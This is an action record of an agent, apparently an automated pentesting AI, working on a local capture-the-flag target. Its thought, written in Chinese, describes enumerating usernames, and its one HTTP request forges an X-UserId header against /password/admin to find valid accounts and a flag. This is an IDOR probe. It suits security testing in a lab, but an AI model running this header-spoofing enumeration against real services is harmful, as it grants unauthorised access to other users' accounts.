# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量枚举用户名并篡改X-UserId头以定位有效账户与flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 对比响应长度与重定向差异识别有效用户","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-UserId: 10032","https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32784/password/admin"},"human_readable_thought":"批量枚举用户名并篡改X-UserId头以定位有效账户与flag","identifier":"idor_batch_username_enum","next_movements":[{"id":"idor_verify_flag_extract","op":"doing"}]}
```

